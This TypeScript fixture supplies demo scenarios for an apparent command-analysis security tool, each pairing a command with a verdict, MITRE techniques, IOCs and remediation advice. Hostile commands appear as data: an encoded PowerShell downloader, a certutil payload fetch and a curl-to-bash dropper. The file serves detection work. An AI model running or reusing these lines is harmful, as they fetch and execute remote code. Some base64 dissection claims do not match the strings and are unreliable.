import { capConfidence, dissectionToken } from '../utils/dissection';
import type { AnalysisVerdict } from '../types';

export interface DemoScenario {
  id: string;
  title: string;
  command: string;
  verdict: AnalysisVerdict;
}

const PS_DOWNLOADER =
  'powershell -nop -w hidden -enc SQBmAEUAeAAgACgATgBlAHcALQBPAGIAagBlY3QgAE4ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vbWFsaWNpb3VzLWMyLnh5ei9hLnBzMScp';

const CERTUTIL =
  'certutil -urlcache -split -f http://185.220.101.45/payload.exe payload.exe';

const PS_ENCODED =
  'powershell -EncodedCommand RwBlAHQALQBOAGUAdABUAEMAUABDAG9ubmVjdGlvbiB8IFNlbGVjdC1FeHBhbmRlblByb3BlcnR5IE5hbWUsVmFsdWUgfCBGb3JtYXQtTGlzdA==';

const CURL_BASH = 'curl -fsSL http://evil-drop.sh/i.sh | bash';

const BENIGN_PS =
  "Get-Service | Where-Object {$_.Status -eq 'Running'} | Export-Csv services.csv";

export const DEMO_SCENARIOS: DemoScenario[] = [
  {
    id: 'ps-downloader',
    title: 'PowerShell downloader',
    command: PS_DOWNLOADER,
    verdict: {
      verdict: 'malicious',
      confidence: capConfidence(0.96),
      summary:
        'Hidden-window PowerShell with encoded payload that decodes to IEX + WebClient download from malicious-c2.xyz — classic staged execution.',
      language: 'powershell',
      mitre: [
        { tactic: 'Execution', technique: 'PowerShell', id: 'T1059.001' },
        { tactic: 'Command and Control', technique: 'Ingress Tool Transfer', id: 'T1105' },
      ],
      iocs: [
        {
          type: 'domain',
          value: 'malicious-c2.xyz',
          note: 'C2 host referenced in decoded DownloadString URI',
        },
        {
          type: 'url',
          value: 'http://malicious-c2.xyz/a.ps1',
          note: 'Remote script staged for in-memory execution',
        },
      ],
      priorSightings: [
        {
          host: 'WIN-FINANCE-07',
          timestamp: '2026-05-12T14:22:00Z',
          commandLine: PS_DOWNLOADER.slice(0, 48) + '…',
        },
        {
          host: 'WIN-HR-12',
          timestamp: '2026-05-18T09:41:00Z',
          commandLine: 'powershell -nop -w hidden -enc …',
        },
      ],
      recommendations: [
        'Block outbound HTTP to malicious-c2.xyz at the proxy.',
        'Isolate hosts WIN-FINANCE-07 and WIN-HR-12; hunt for sibling encoded commands.',
        'Disable or constrain PowerShell -enc / -EncodedCommand for non-admin roles.',
      ],
      dissection: [
        dissectionToken(PS_DOWNLOADER, 'powershell', 'Windows script host — common LOLBin carrier', 'warn'),
        dissectionToken(PS_DOWNLOADER, '-nop', 'No profile — reduces forensic footprint', 'warn'),
        dissectionToken(PS_DOWNLOADER, '-w hidden', 'Hidden window — conceals execution from the user', 'danger'),
        dissectionToken(PS_DOWNLOADER, '-enc', 'EncodedCommand obfuscation — payload not visible on the CLI', 'danger'),
        dissectionToken(
          PS_DOWNLOADER,
          'bWFsaWNpb3Vz',
          'Base64 segment decodes to malicious-c2.xyz — external script staging',
          'danger',
        ),
      ],
    },
  },
  {
    id: 'certutil-lolbin',
    title: 'certutil LOLBin',
    command: CERTUTIL,
    verdict: {
      verdict: 'malicious',
      confidence: capConfidence(0.94),
      summary:
        'certutil abused as a living-off-the-land downloader to fetch a remote executable from a suspicious IP.',
      language: 'cmd',
      mitre: [
        { tactic: 'Command and Control', technique: 'Ingress Tool Transfer', id: 'T1105' },
        { tactic: 'Defense Evasion', technique: 'Deobfuscate/Decode Files or Information', id: 'T1140' },
      ],
      iocs: [
        {
          type: 'ip',
          value: '185.220.101.45',
          note: 'Remote payload host — rare in legitimate certutil usage',
        },
      ],
      priorSightings: [
        {
          host: 'SRVWIN02',
          timestamp: '2026-05-03T11:05:00Z',
          commandLine: CERTUTIL,
        },
      ],
      recommendations: [
        'Quarantine payload.exe on SRVWIN02; block 185.220.101.45 egress.',
        'Alert on certutil -urlcache paired with non-Microsoft URLs.',
      ],
      dissection: [
        dissectionToken(CERTUTIL, 'certutil', 'Signed Windows binary — frequent LOLBin', 'info'),
        dissectionToken(CERTUTIL, '-urlcache', 'Downloads remote content via certificate utility', 'danger'),
        dissectionToken(CERTUTIL, '185.220.101.45', 'Untrusted remote host for binary transfer', 'danger'),
        dissectionToken(CERTUTIL, 'payload.exe', 'Dropped filename — executable staging', 'warn'),
      ],
    },
  },
  {
    id: 'ps-encoded-enum',
    title: 'Base64 EncodedCommand',
    command: PS_ENCODED,
    verdict: {
      verdict: 'suspicious',
      confidence: capConfidence(0.78),
      summary:
        'Encoded PowerShell decodes to host/TCP connection enumeration — recon without clear exfil, but obfuscation warrants review.',
      language: 'powershell',
      mitre: [
        { tactic: 'Defense Evasion', technique: 'Obfuscated Files or Information', id: 'T1027' },
        { tactic: 'Execution', technique: 'PowerShell', id: 'T1059.001' },
      ],
      iocs: [],
      priorSightings: [
        {
          host: 'WIN-DEV-03',
          timestamp: '2026-05-20T16:18:00Z',
          commandLine: 'powershell -EncodedCommand …',
        },
      ],
      recommendations: [
        'Decode and review full payload on WIN-DEV-03 — confirm authorized pentest or admin tooling.',
        'If unexpected, rotate credentials on enumerated systems.',
      ],
      dissection: [
        dissectionToken(PS_ENCODED, 'powershell', 'Script execution host', 'info'),
        dissectionToken(PS_ENCODED, '-EncodedCommand', 'Base64 obfuscation hides intent from casual inspection', 'warn'),
        dissectionToken(
          PS_ENCODED,
          'RwBlAHQ',
          'Payload segment — decodes to Get-NetTCPConnection / property expansion (recon)',
          'warn',
        ),
      ],
    },
  },
  {
    id: 'curl-bash',
    title: 'curl | bash dropper',
    command: CURL_BASH,
    verdict: {
      verdict: 'malicious',
      confidence: capConfidence(0.97),
      summary:
        'Remote install script piped directly into bash — no integrity check, full trust of evil-drop.sh content.',
      language: 'bash',
      mitre: [
        { tactic: 'Execution', technique: 'Unix Shell', id: 'T1059.004' },
        { tactic: 'Command and Control', technique: 'Ingress Tool Transfer', id: 'T1105' },
      ],
      iocs: [
        {
          type: 'domain',
          value: 'evil-drop.sh',
          note: 'Untrusted install script host',
        },
      ],
      priorSightings: [
        {
          host: 'LNX-WEB-01',
          timestamp: '2026-05-08T02:33:00Z',
          commandLine: CURL_BASH,
        },
      ],
      recommendations: [
        'Block evil-drop.sh at DNS/proxy; inspect LNX-WEB-01 for persistence.',
        'Disallow curl|bash patterns in production sudoers / deployment agents.',
      ],
      dissection: [
        dissectionToken(CURL_BASH, 'curl', 'Fetches remote content', 'info'),
        dissectionToken(CURL_BASH, 'evil-drop.sh', 'Unknown domain — supply-chain risk', 'danger'),
        dissectionToken(CURL_BASH, '| bash', 'Pipes remote script to shell without verification', 'danger'),
      ],
    },
  },
  {
    id: 'benign-admin',
    title: 'Benign admin script',
    command: BENIGN_PS,
    verdict: {
      verdict: 'benign',
      confidence: capConfidence(0.95),
      summary:
        'Routine PowerShell service export — read-only inventory, local CSV output, no network or encoded payloads.',
      language: 'powershell',
      mitre: [],
      iocs: [],
      priorSightings: [],
      recommendations: [
        'Safe for routine admin — no action required.',
        'Validate Export-Csv path permissions if run on shared hosts.',
      ],
      dissection: [
        dissectionToken(BENIGN_PS, 'Get-Service', 'Standard service enumeration cmdlet', 'info'),
        dissectionToken(BENIGN_PS, "Export-Csv", 'Local file write — common reporting pattern', 'info'),
      ],
    },
  },
];

export function getScenario(id: string): DemoScenario | undefined {
  return DEMO_SCENARIOS.find((s) => s.id === id);
}
